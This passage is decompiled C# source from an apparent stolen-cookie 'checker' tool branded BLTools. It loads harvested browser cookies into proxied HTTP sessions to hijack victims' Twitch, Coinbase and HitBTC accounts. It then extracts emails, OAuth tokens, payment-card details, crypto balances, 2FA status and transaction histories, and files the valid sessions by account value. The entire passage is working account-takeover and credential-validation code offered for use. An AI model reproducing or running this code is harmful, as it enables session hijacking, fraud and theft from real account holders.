								"[{\"operationName\":\"ChannelRoot_AboutPanel\",\"variables\":{\"channelLogin\":\"",
								login,
								"\",\"skipSchedule\":true},\"extensions\":{\"persistedQuery\":{\"version\":1,\"sha256Hash\":\"6089531acef6c09ece01b440c41978f4c8dc60cb4fa0124c9a9d3f896709b6c6\"}}},{\"operationName\":\"VideoManagerQuery_ChannelVideos\",\"variables\":{\"id\":\"",
								text7,
								"\",\"first\":20,\"after\":null},\"extensions\":{\"persistedQuery\":{\"version\":1,\"sha256Hash\":\"84d4173c52bb87af461c5435c535b93354cf51fd5aeef5c67e7574bd2df20c8d\"}}},{\"operationName\":\"BitsAutoRefillTab\",\"variables\":{},\"extensions\":{\"persistedQuery\":{\"version\":1,\"sha256Hash\":\"7fab97d67c3f10f9d2b380496d191fd997924ffe68920737318c68c44551a9b4\"}}},{\"operationName\":\"PaymentMethodsTab_UserPaymentMethods\",\"variables\":{\"internationalDisabled\":false},\"extensions\":{\"persistedQuery\":{\"version\":1,\"sha256Hash\":\"83e66a1acb46de209e3f25a4a7a613e5097c09b7acdab893ed74c00f7a33bddb\"}}}]"
							}), "text/plain;charset=UTF-8").ToString();
							string subs = string.Empty;
							string bits = string.Empty;
							string videos = string.Empty;
							string text8 = string.Empty;
							string paymentsMethod = string.Empty;
							int num3 = 0;
							if (text4.Contains(login))
							{
								bits = MainWindow.Pars(text4, "\"bitsBalance\":", ",", 0);
								if (bits == "null")
								{
									bits = "0";
								}
								subs = MainWindow.Pars(text4, "\"followers\":{\"totalCount\":", ",", 0);
								videos = MainWindow.Pars(text4, "\"managedVideos\":{\"totalCount\":", ",", 0);
								text8 = MainWindow.Pars(text4, "\"email\":\"", "\"", 0);
								string text9 = string.Empty;
								string text10 = string.Empty;
								string text11 = string.Empty;
								string text12 = string.Empty;
								string[] array4 = text4.Substrings("{\"chargeInstrumentID\":\"", "\"PaymentMethod\"}", StringComparison.Ordinal);
								if (array4.Length != 0)
								{
									for (int i = 0; i < array4.Length; i++)
									{
										if (array4[i].Contains("CREDIT_CARD"))
										{
											text12 = MainWindow.Pars(array4[i], "\"cardType\":\"", "\"", 0);
											if (text12 != "")
											{
												num3++;
												text9 = MainWindow.Pars(array4[i], "\"expirationYear\":", ",", 0);
												text10 = MainWindow.Pars(array4[i], "\"expirationMonth\":", ",", 0);
												text11 = MainWindow.Pars(array4[i], "\"lastFour\":\"", "\"", 0);
												text12 = string.Concat(new string[]
												{
													text12,
													" - ",
													text11,
													" Exp: ",
													text10,
													"/",
													text9
												});
												paymentsMethod = text12;
											}
											else
											{
												paymentsMethod = "No Payments Methods";
											}
										}
										if (array4[i].Contains("PAYPAL"))
										{
											num3++;
											text12 = "PAYPAL";
											paymentsMethod = text12;
										}
									}
									if (paymentsMethod == "")
									{
										paymentsMethod = "No Payments Methods";
									}
								}
								else
								{
									paymentsMethod = "No Payments Methods";
								}
							}
							else
							{
								bits = "0";
								subs = "0";
								videos = "0";
								text8 = "ErrorEmailCheck";
								paymentsMethod = "ErrorPaymentsMethodCheck";
							}
							if (this.soft)
							{
								if (MainWindow.twitch_sfl && Convert.ToInt32(subs) >= Convert.ToInt32(MainWindow.twsubs))
								{
									this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text5,
										"\\[BLTools] Full Logs\\[",
										subs,
										" sub] [",
										bits,
										" bits] [",
										num3.ToString(),
										" payMethods] ",
										folder
									}));
									string text13 = string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text5,
										"\\[BLTools] Full Logs\\[",
										subs,
										" sub] [",
										bits,
										" bits] [",
										num3.ToString(),
										" payMethods] ",
										folder,
										"\\[BLTools] CheCkeR"
									});
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text13))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text13);
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										text13,
										"\\[",
										subs,
										" sub] [",
										videos,
										" videos] [",
										bits,
										" bits] [",
										num3.ToString(),
										" payMethod].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nBits: ",
										bits,
										"\r\nLogin: ",
										login,
										"\r\nEmail: ",
										text8,
										"\r\nChannel: https://twitch.tv/",
										login,
										"\r\nVideos: ",
										videos,
										"\r\nFollowers: ",
										subs,
										"\r\nPaymentsMethod: ",
										paymentsMethod,
										"\r\n-----API OAuth Tokens-----\r\nAuthorization: OAuth ",
										text2,
										"\r\nClient-Id: ",
										text6,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									Alphaleonis.Win32.Filesystem.File.AppendAllText(text13 + "\\cookies_" + login + ".txt", text);
								}
								string text14 = this.resfold + "\\Twitch Cookies";
								if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text14))
								{
									Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text14);
								}
								Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
								{
									this.PathToFolder,
									"\\",
									text14,
									"\\[",
									subs,
									" sub] [",
									videos,
									" videos] [",
									bits,
									" bits] [",
									num3.ToString(),
									" payMethod] [",
									login,
									"].txt"
								}), text);
								if (bits == "0")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text5 + "\\NoBits.txt", string.Concat(new string[]
									{
										link,
										"\r\nBits: ",
										bits,
										"\r\nLogin: ",
										login,
										"\r\nEmail: ",
										text8,
										"\r\nChannel: https://twitch.tv/",
										login,
										"\r\nVideos: ",
										videos,
										"\r\nFollowers: ",
										subs,
										"\r\nPaymentsMethod: ",
										paymentsMethod,
										"\r\n-----API OAuth Tokens-----\r\nAuthorization: OAuth ",
										text2,
										"\r\nClient-Id: ",
										text6,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								else
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text5 + "\\Bits.txt", string.Concat(new string[]
									{
										link,
										"\r\nBits: ",
										bits,
										"\r\nLogin: ",
										login,
										"\r\nEmail: ",
										text8,
										"\r\nChannel: https://twitch.tv/",
										login,
										"\r\nVideos: ",
										videos,
										"\r\nFollowers: ",
										subs,
										"\r\nPaymentsMethod: ",
										paymentsMethod,
										"\r\n-----API OAuth Tokens-----\r\nAuthorization: OAuth ",
										text2,
										"\r\nClient-Id: ",
										text6,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text5 + "\\Bits\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text5 + "\\Bits\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text5,
										"\\Bits\\[",
										bits,
										" bits] [",
										subs,
										" sub] [",
										videos,
										" videos] [",
										num3.ToString(),
										" payMethod].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nBits: ",
										bits,
										"\r\nLogin: ",
										login,
										"\r\nEmail: ",
										text8,
										"\r\nChannel: https://twitch.tv/",
										login,
										"\r\nVideos: ",
										videos,
										"\r\nFollowers: ",
										subs,
										"\r\nPaymentsMethod: ",
										paymentsMethod,
										"\r\n-----API OAuth Tokens-----\r\nAuthorization: OAuth ",
										text2,
										"\r\nClient-Id: ",
										text6,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (Convert.ToInt32(subs) >= Convert.ToInt32(MainWindow.twsubs) || bits != "0")
								{
									base.Dispatcher.BeginInvoke(new MethodInvoker(delegate()
									{
										System.Windows.Controls.TextBox textBox = this.textBox11;
										textBox.Text = string.Concat(new string[]
										{
											textBox.Text,
											"[Twitch] : Bits: ",
											bits,
											" | Videos: ",
											videos,
											" | Followers: ",
											subs,
											" | PaymentsMethod: ",
											paymentsMethod,
											" | https://twitch.tv/",
											login,
											"\r\n"
										});
									}), Array.Empty<object>());
								}
								if (text2 != "")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text5 + "\\Tokens.txt", text2 + "\r\n");
								}
								if (subs != "0")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text5 + "\\Followers.txt", string.Concat(new string[]
									{
										link,
										"\r\nBits: ",
										bits,
										"\r\nLogin: ",
										login,
										"\r\nEmail: ",
										text8,
										"\r\nChannel: https://twitch.tv/",
										login,
										"\r\nVideos: ",
										videos,
										"\r\nFollowers: ",
										subs,
										"\r\nPaymentsMethod: ",
										paymentsMethod,
										"\r\n-----API OAuth Tokens-----\r\nAuthorization: OAuth ",
										text2,
										"\r\nClient-Id: ",
										text6,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text5 + "\\Followers\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text5 + "\\Followers\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text5,
										"\\Followers\\[",
										subs,
										" sub] [",
										videos,
										" videos] [",
										bits,
										" bits] [",
										num3.ToString(),
										" payMethod].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nBits: ",
										bits,
										"\r\nLogin: ",
										login,
										"\r\nEmail: ",
										text8,
										"\r\nChannel: https://twitch.tv/",
										login,
										"\r\nVideos: ",
										videos,
										"\r\nFollowers: ",
										subs,
										"\r\nPaymentsMethod: ",
										paymentsMethod,
										"\r\n-----API OAuth Tokens-----\r\nAuthorization: OAuth ",
										text2,
										"\r\nClient-Id: ",
										text6,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (videos != "0")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text5 + "\\Videos.txt", string.Concat(new string[]
									{
										link,
										"\r\nBits: ",
										bits,
										"\r\nLogin: ",
										login,
										"\r\nEmail: ",
										text8,
										"\r\nChannel: https://twitch.tv/",
										login,
										"\r\nVideos: ",
										videos,
										"\r\nFollowers: ",
										subs,
										"\r\nPaymentsMethod: ",
										paymentsMethod,
										"\r\n-----API OAuth Tokens-----\r\nAuthorization: OAuth ",
										text2,
										"\r\nClient-Id: ",
										text6,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text5 + "\\Videos\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text5 + "\\Videos\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text5,
										"\\Videos\\[",
										videos,
										" videos] [",
										subs,
										" sub] [",
										bits,
										" bits] [",
										num3.ToString(),
										" payMethod].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nBits: ",
										bits,
										"\r\nLogin: ",
										login,
										"\r\nEmail: ",
										text8,
										"\r\nChannel: https://twitch.tv/",
										login,
										"\r\nVideos: ",
										videos,
										"\r\nFollowers: ",
										subs,
										"\r\nPaymentsMethod: ",
										paymentsMethod,
										"\r\n-----API OAuth Tokens-----\r\nAuthorization: OAuth ",
										text2,
										"\r\nClient-Id: ",
										text6,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (!(paymentsMethod == "ErrorPaymentsMethodCheck") && !(paymentsMethod == "No Payments Methods"))
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text5 + "\\PaymentsMethod.txt", string.Concat(new string[]
									{
										link,
										"\r\nBits: ",
										bits,
										"\r\nLogin: ",
										login,
										"\r\nEmail: ",
										text8,
										"\r\nChannel: https://twitch.tv/",
										login,
										"\r\nVideos: ",
										videos,
										"\r\nFollowers: ",
										subs,
										"\r\nPaymentsMethod: ",
										paymentsMethod,
										"\r\n-----API OAuth Tokens-----\r\nAuthorization: OAuth ",
										text2,
										"\r\nClient-Id: ",
										text6,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text5 + "\\PaymentsMethod\\"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text5 + "\\PaymentsMethod\\");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text5,
										"\\PaymentsMethod\\[",
										num3.ToString(),
										" payMethod] [",
										subs,
										" sub] [",
										videos,
										" videos] [",
										bits,
										" bits].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nBits: ",
										bits,
										"\r\nLogin: ",
										login,
										"\r\nEmail: ",
										text8,
										"\r\nChannel: https://twitch.tv/",
										login,
										"\r\nVideos: ",
										videos,
										"\r\nFollowers: ",
										subs,
										"\r\nPaymentsMethod: ",
										paymentsMethod,
										"\r\n-----API OAuth Tokens-----\r\nAuthorization: OAuth ",
										text2,
										"\r\nClient-Id: ",
										text6,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.twitchCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x0600001D RID: 29 RVA: 0x0000AE80 File Offset: 0x00009080
		private string CoinbaseChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:96.0) Gecko/20100101 Firefox/96.0";
						}
						string text = string.Empty;
						if (this.soft)
						{
							foreach (string text2 in source.Distinct<string>())
							{
								try
								{
									if (text2.Contains("\t") && text2.Contains(".") && text2.Contains("/") && text2.Split(new char[]
									{
										'\t'
									})[0].Contains("coinbase.com") && !httpRequest.Cookies.ContainsKey(text2.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text2.Split(new char[]
										{
											'\t'
										})[5], text2.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.coinbase_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ContainsKey("jwt") || !httpRequest.Cookies.ContainsKey("_coinbase_session"))
						{
							result = "false";
							break;
						}
						httpRequest.AddHeader("x-cb-is-logged-in", "true");
						string text3 = httpRequest.Get("https://www.coinbase.com/api/v2/hold-balances", null).ToString();
						if (text3.Contains("\"total_portfolio_balance\":{"))
						{
							string text4 = this.resfold + "\\Coinbase";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4);
							}
							string balance = MainWindow.Pars(text3, "\"total_portfolio_balance\":{", "}", 0);
							string text5 = MainWindow.Pars(balance, "\"amount\":\"", "\"", 0);
							string str = MainWindow.Pars(balance, "\"currency\":\"", "\"", 0);
							balance = text5 + " " + str;
							text3 = httpRequest.Get("https://www.coinbase.com/api/v2/user/second-factor", null).ToString();
							string tfa = MainWindow.Pars(text3, "\"method\":\"", "\"", 0);
							string tfadis = MainWindow.Pars(text3, "\"can_disable\":", "}", 0);
							text3 = httpRequest.Get("https://www.coinbase.com/api/v2/user", null).ToString();
							string email = MainWindow.Pars(text3, "\"email\":\"", "\"", 0);
							string refm = MainWindow.Pars(text3, "\"referral_money\":", "}", 0);
							string str2 = MainWindow.Pars(refm, "\"amount\":\"", "\"", 0);
							string str3 = MainWindow.Pars(refm, "\"currency\":\"", "\"", 0);
							refm = str2 + " " + str3;
							if (this.soft)
							{
								if (text5 == "0.00")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\NoBalance.txt", string.Concat(new string[]
									{
										link,
										"\r\nBalance: ",
										balance,
										" | Ref Balance: ",
										refm,
										" | 2FA: ",
										tfa,
										" | Can Disable 2FA: ",
										tfadis,
										" | Email: ",
										email,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								else
								{
									base.Dispatcher.BeginInvoke(new MethodInvoker(delegate()
									{
										System.Windows.Controls.TextBox textBox = this.textBox11;
										textBox.Text = string.Concat(new string[]
										{
											textBox.Text,
											"[Coinbase] : Balance: ",
											balance,
											" | Ref Balance: ",
											refm,
											" | 2FA: ",
											tfa,
											" | Can Disable 2FA: ",
											tfadis,
											" | Email: ",
											email,
											"\r\n"
										});
									}), Array.Empty<object>());
									if (MainWindow.coinbase_sfl)
									{
										this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\[",
											balance,
											"] ",
											folder
										}));
										string text6 = string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\[",
											balance,
											"] ",
											folder,
											"\\[BLTools] CheCkeR"
										});
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text6))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text6);
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											text6,
											"\\[",
											balance,
											"] [",
											tfa,
											"] [",
											email,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nBalance: ",
											balance,
											" | Ref Balance: ",
											refm,
											" | 2FA: ",
											tfa,
											" | Can Disable 2FA: ",
											tfadis,
											" | Email: ",
											email,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Balance.txt", string.Concat(new string[]
									{
										link,
										"\r\nBalance: ",
										balance,
										" | Ref Balance: ",
										refm,
										" | 2FA: ",
										tfa,
										" | Can Disable 2FA: ",
										tfadis,
										" | Email: ",
										email,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								string text7 = this.resfold + "\\Coinbase Cookies";
								if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text7))
								{
									Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text7);
								}
								Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
								{
									this.PathToFolder,
									"\\",
									text7,
									"\\[",
									balance,
									"] [",
									tfa,
									"] [",
									email,
									"].txt"
								}), text);
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.coinbaseCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x0600001E RID: 30 RVA: 0x0000BA84 File Offset: 0x00009C84
		private string HitBTCChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.AddHeader("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9");
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/97.0.4692.71 Safari/537.36";
						}
						string validecook = string.Empty;
						if (this.soft)
						{
							foreach (string text in source.Distinct<string>())
							{
								try
								{
									if (text.Contains("\t") && text.Contains(".") && text.Contains("/") && text.Split(new char[]
									{
										'\t'
									})[0].Contains("hitbtc.com") && !httpRequest.Cookies.ContainsKey(text.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text.Split(new char[]
										{
											'\t'
										})[5], text.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.hitbtc_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											validecook = string.Concat(new string[]
											{
												validecook,
												text.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											validecook = string.Concat(new string[]
											{
												validecook,
												text.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ToString().Contains("SESSID") && !httpRequest.Cookies.ToString().Contains("csrf"))
						{
							result = "false";
							break;
						}
						string value = MainWindow.Pars(httpRequest.Cookies.ToString(), "csrf=", ";", 0);
						string text2 = httpRequest.Get("https://hitbtc.com/settings/general", null).ToString();
						if (text2.Contains("\"email\":\""))
						{
							string fold = this.resfold + "\\HitBTC";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + fold))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + fold);
							}
							string email = MainWindow.Pars(text2, "\"email\":\"", "\"", 0);
							httpRequest.AddHeader("Accept", "*/*");
							httpRequest.AddHeader("x-csrf-token", value);
							httpRequest.AddHeader("X-Requested-With", "XMLHttpRequest");
							text2 = httpRequest.Get("https://hitbtc.com/reports/account-transactions?limit=10&email=" + email, null).ToString();
							string text3 = string.Empty;
							string[] trans = text2.Substrings("{\"idStr\":\"", "}", StringComparison.Ordinal);
							if (trans.Length != 0)
							{
								for (int i = 0; i < trans.Length; i++)
								{
									string text4 = MainWindow.Pars(trans[i], "\"typeStr\":\"", "\"", 0);
									string text5 = MainWindow.Pars(trans[i], "\"currency\":\"", "\"", 0);
									string text6 = MainWindow.Pars(trans[i], "\"amount\":\"", "\"", 0);
									string text7 = MainWindow.Pars(trans[i], "\"balance\":\"", "\"", 0);
									string text8 = MainWindow.Pars(trans[i], "\"status\":\"", "\"", 0);
									string value2 = MainWindow.Pars(trans[i], "\"created\":", ",", 0);
									long seconds = Convert.ToInt64(value2);
									text3 = string.Concat(new string[]
									{
										text3,
										"\t",
										text4,
										" | Amout: ",
										text6,
										" ",
										text5,
										" | Remained Balance: ",
										text7,
										" ",
										text5,
										" | Created: ",
										DateTimeOffset.FromUnixTimeSeconds(seconds).UtcDateTime.ToString(),
										" | Status: ",
										text8,
										"\r\n"
									});
								}
								if (this.soft)
								{
									base.Dispatcher.BeginInvoke(new MethodInvoker(delegate()
									{
										System.Windows.Controls.TextBox textBox = this.textBox11;
										textBox.Text = string.Concat(new string[]
										{
											textBox.Text,
											"[HitBTC] : Email: ",
											email,
											" | Transactions: ",
											trans.Length.ToString(),
											"\r\n"
										});
									}), Array.Empty<object>());
									if (MainWindow.hitbtc_sfl)
									{
										this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											fold,
											"\\[BLTools] Full Logs\\[",
											trans.Length.ToString(),
											" trans] ",
											folder
										}));
										string text9 = string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											fold,
											"\\[BLTools] Full Logs\\[",
											trans.Length.ToString(),
											" trans] ",
											folder,
											"\\[BLTools] CheCkeR"
										});
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text9))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text9);
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(text9 + "\\" + trans.Length.ToString() + " transactions.txt", string.Concat(new string[]
										{
											link,
